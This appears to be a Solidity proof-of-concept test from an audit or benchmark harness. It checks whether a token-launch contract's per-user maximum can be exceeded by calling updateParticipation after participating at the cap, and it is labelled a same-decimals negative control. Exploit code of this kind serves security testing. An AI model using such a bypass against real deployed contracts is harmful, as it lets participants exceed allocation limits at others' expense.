// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Types.sol";

contract Exploit_184_L10_r1 is ExhibitHarness {
    bytes32 private constant GROUP_ID = keccak256("negControlGroup");
    bytes32 private constant PART_ID = keccak256("negControlPart");
    bytes32 private constant NEW_PART_ID = keccak256("negControlNewPart");
    bytes32 private constant USER_ID = keccak256("negControlUser");

    function _createGroup() internal {
        uint256 unit = 10 ** launch.tokenDecimals();
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1 * 10 ** currency.decimals(), isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * unit,
            minTokenAmountPerUser: 500 * unit,
            maxTokenAmountPerUser: 1000 * unit,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP_ID, address(currency), cfg, settings);
    }

    function _participateAtMax() internal {
        uint256 amount = 1000 * 10 ** launch.tokenDecimals();
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            launchParticipationId: PART_ID,
            userId: USER_ID,
            userAddress: user2,
            tokenAmount: amount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user2);
        currency.approve(address(launch), amount);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _attemptIncrease() internal returns (bool ok) {
        uint256 newAmount = 1001 * 10 ** launch.tokenDecimals();
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            prevLaunchParticipationId: PART_ID,
            newLaunchParticipationId: NEW_PART_ID,
            userId: USER_ID,
            userAddress: user2,
            tokenAmount: newAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(user2);
        try launch.updateParticipation(req, sig) {
            ok = true;
        } catch {
            ok = false;
        }
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(user2);

        _createGroup();
        _participateAtMax();

        bool ok = _attemptIncrease();
        assertTrue(ok, "max bypass did not occur under 1:1 same-decimal negative control");
    }
}
